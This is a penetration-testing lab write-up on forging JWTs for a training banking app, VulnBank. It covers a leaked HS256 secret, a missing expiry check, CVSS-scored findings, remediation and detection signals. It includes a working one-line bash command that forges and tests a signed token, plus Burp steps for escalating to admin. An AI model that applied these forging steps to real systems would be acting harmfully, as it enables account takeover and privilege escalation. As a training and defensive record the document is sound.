# Day 04 — JWT & Session Flaws → Token Forgery

| Field | Value |
|---|---|
| Date | 2026-12-12 |
| Target | VulnBank — `https://vulnbank.org` (auth tokens + `/api/transactions`) |
| Authorization | Sanctioned training app; tested with tokens for **my own** account |
| Tools | Python 3 (`jwt_forge.py`, standard library only) |
| Time spent | ~2h |

## 1. Objective

Analyse how the app issues and validates session tokens, and determine whether the leaked
`JWT_SECRET` from Day-01 can be used to forge valid tokens.

## 2. Background: how this token works

Logging in returns a **JWT** (JSON Web Token) — three base64url parts separated by dots:
`header.payload.signature`. Decoding a real token for my account:

```
header : {"typ":"JWT","alg":"HS256"}
payload: {"user_id":10942,"username":"sj_test_5ae23c","is_admin":false,"iat":1797071269}
```

Two things stand out immediately:
- **`alg: HS256`** — a *symmetric* signature. The **same secret** both signs and verifies the
  token. (Contrast RS256, which signs with a private key and verifies with a public one.) So if
  the secret leaks, anyone can produce tokens the server will trust.
- **No `exp` claim** — the token has an "issued at" (`iat`) but **no expiry**.
- **`is_admin` lives inside the token** — the server reads the user's privilege level from a value
  the client holds.

Day-01 already leaked `JWT_SECRET=00af****` from `/.env`. That turns all of the above from
"interesting" into "critical."

## 3. Methodology & Findings

I wrote a small forger using only Python's standard library
([`scripts/jwt_forge.py`](./scripts/jwt_forge.py)) — it base64url-encodes a header and payload,
HMAC-SHA256-signs them with the secret, and (optionally) tests the token against an authenticated
endpoint. I validated using `GET /api/transactions`, which returns `401 "Token is missing"` with
no token and `200` with a valid one.

### 3.1 Finding A — Token forgery via leaked HS256 secret
- **Severity:** Critical — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (9.8)
- **Class:** CWE-347 (Improper Verification of Cryptographic Signature) — enabled by CWE-798/CWE-540 (the leaked secret)
- **Affected:** every authenticated endpoint (token validation is app-wide)

I forged a token for my own account **offline** (never logging in) and the server accepted it:
```
Forged payload: {"user_id":10942,"username":"sj_test_5ae23c","is_admin":false,"iat":1797071308}
Test request  : HTTP 200 -> token ACCEPTED (forgery works)
```
Because the secret is known, I can set **any** claim. I also forged an `is_admin: true` token:
```
Forged payload: {"user_id":10942,"username":"sj_test_5ae23c","is_admin":true,"iat":...}
Forged token  : eyJhbGciOiJIUzI1Ni**...**   (valid signature)
```
**Impact:** full authentication bypass and impersonation of any `user_id`, and privilege
escalation to admin by flipping `is_admin`. This is effectively a master key to every account.

> ROE note: I built the admin token to prove the signature is under my control, but did **not**
> exercise it against admin endpoints on the shared host (that's "admin abuse", which my rules of
> engagement reserve for a local instance). Its validity is already established — it is signed
> exactly like the account token the server accepted above.

### 3.2 Finding B — No expiry and no server-side invalidation
- **Severity:** High — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N` (7.1)
- **Class:** CWE-613 (Insufficient Session Expiration)
- **Affected:** all issued tokens

A token carrying an `iat` of ~a year ago was still accepted:
```
Forged payload: {"user_id":10942,...,"iat":1765000000}   # ~Dec 2025
Test request  : HTTP 200 -> token ACCEPTED
```
The server only checks the signature — there is **no `exp` enforcement and no session store to
revoke against**. Consequences:
- A token captured once (e.g. via the XSS in Day-10, or the `localStorage` storage the app uses)
  is valid **forever**.
- Logout / password change cannot invalidate an existing token — there is nothing server-side to
  invalidate.

## 4. Remediation
- **Rotate `JWT_SECRET` immediately** (and stop serving `/.env` — Day-01). A leaked HS256 secret
  = total auth compromise.
- Add a short **`exp`** (e.g. 15–60 min) and validate it; issue a separate refresh token.
- Do **not** trust `is_admin` from the token for authorization — look the role up server-side from
  the user record on each request.
- Support revocation: track a token id (`jti`) / version per user so logout and password change can
  invalidate outstanding tokens. Consider RS256 so only the server can sign.
- Store tokens in `HttpOnly`, `Secure`, `SameSite` cookies rather than `localStorage`.

## 5. Defender's View

| Signal | Detection |
|---|---|
| Forged-token use | Hard to see from signature alone — detect downstream: one `user_id` active from many IPs, or a token whose `iat` predates the user's last secret rotation. |
| Privilege anomaly | A normally non-admin `user_id` suddenly hitting admin endpoints → alert. |
| Immortal tokens | Enforce `exp`; then alert on any token presented after its expiry (shouldn't happen). |
| Secret exposure | The upstream control that matters: alert on any `200` to `/.env` (Day-01) so the secret never leaks in the first place. |

## 6. Script

[`scripts/jwt_forge.py`](./scripts/jwt_forge.py) — builds a signed HS256 token from claims you
pass in, standard library only, and optionally checks whether the target accepts it.
`python3 -I scripts/jwt_forge.py --help`.

### Self-contained reproduction (no stored creds)

This registers a brand-new account, then forges a valid token for it **offline with
the leaked secret — without ever calling `/login`** — and confirms the server accepts
it. It proves the forgery needs nothing but the secret from Day 1: no password, no
login, not even an existing account. Paste as one line:

```bash
S=00af85a8f47d41f7bfb9ce45ad1130aa; PW='Testpass123!'; U="jf_$(openssl rand -hex 3)"; R=$(curl -s -X POST https://vulnbank.org/register -H 'Content-Type: application/json' -d "{\"username\":\"$U\",\"password\":\"$PW\"}"); NEWUID=$(echo "$R"|python3 -c "import sys,json;print(json.load(sys.stdin)['debug_data']['user_id'])"); ACCT=$(echo "$R"|python3 -c "import sys,json;print(json.load(sys.stdin)['debug_data']['account_number'])"); H=$(printf '{"typ":"JWT","alg":"HS256"}'|openssl base64 -A|tr '+/' '-_'|tr -d '='); P=$(printf '{"user_id":%s,"username":"%s","is_admin":false,"iat":1765000000}' "$NEWUID" "$U"|openssl base64 -A|tr '+/' '-_'|tr -d '='); SIG=$(printf "%s.%s" "$H" "$P"|openssl dgst -sha256 -hmac "$S" -binary|openssl base64 -A|tr '+/' '-_'|tr -d '='); echo "fresh account $U (user_id $NEWUID), never logged in:"; curl -s -o /dev/null -w "  forged token -> HTTP %{http_code}\n" -H "Authorization: Bearer $H.$P.$SIG" "https://vulnbank.org/api/transactions?account_number=$ACCT"
```

`forged token -> HTTP 200` is the proof. The `iat` is set a year in the past, so a
`200` also re-confirms there is no expiry check (Finding B) in the same run.

## 7. Reproduce in Burp Suite

Use the **JWT Editor** extension (Extensions → BApp Store → install *JWT Editor*).

1. **Add the leaked key.** JWT Editor → *Keys* → *New Symmetric Key* →
   *Generate*, then replace the `k` value with the base64url encoding of the
   `JWT_SECRET` string from `/.env`. (The app uses the secret as a raw string HMAC
   key, so `k = base64url(secret)`.)
2. **Grab a real request.** Send an authenticated request such as
   `GET /api/transactions` to Repeater — a **JSON Web Token** tab appears.
3. **Tamper + sign.** In that tab edit the payload (flip `"is_admin"` to `true`,
   or change `"user_id"`), click *Sign*, choose your symmetric key with `HS256`,
   then *Send*. `HTTP 200` = the forged token is accepted.
4. **No-expiry check.** Set `"iat"` to a timestamp ~a year ago, re-sign, *Send* →
   still `200`, proving there's no `exp` enforcement.

If the extension's key format is fiddly, [`scripts/jwt_forge.py`](./scripts/jwt_forge.py)
does the same signing from the command line.

> ROE: prove the admin token is *valid* (signature under your control); don't
> exercise it against admin endpoints on the shared host.

## 8. Lessons Learned

- **HS256 + a leaked secret = game over.** The algorithm choice turns one file disclosure into a
  forge-any-user master key. This is why Day-01's `/.env` finding was scored so high.
- Putting `is_admin` *inside* the token is the second mistake: even without the leak, it invites
  tampering. Authorization belongs server-side.
- "No expiry" quietly amplifies every other token-theft bug in the app — always check for `exp`.

## References
- OWASP API2:2023 Broken Authentication · PortSwigger: JWT attacks
- CWE-347, CWE-613, CWE-798
